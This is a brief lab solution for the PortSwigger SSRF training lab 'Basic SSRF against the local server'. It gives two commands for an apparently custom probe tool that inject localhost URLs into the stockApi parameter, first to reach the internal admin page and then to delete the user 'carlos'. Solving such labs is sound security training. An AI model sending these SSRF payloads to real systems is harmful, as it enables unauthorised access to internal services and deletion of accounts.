# Basic SSRF against the local server

https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost

## Exploit

1. `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target http://localhost/admin`
2. `python -m lib.ssrf.probe <lab-url> --path /product/stock --param stockApi --target 'http://localhost/admin/delete?username=carlos'`
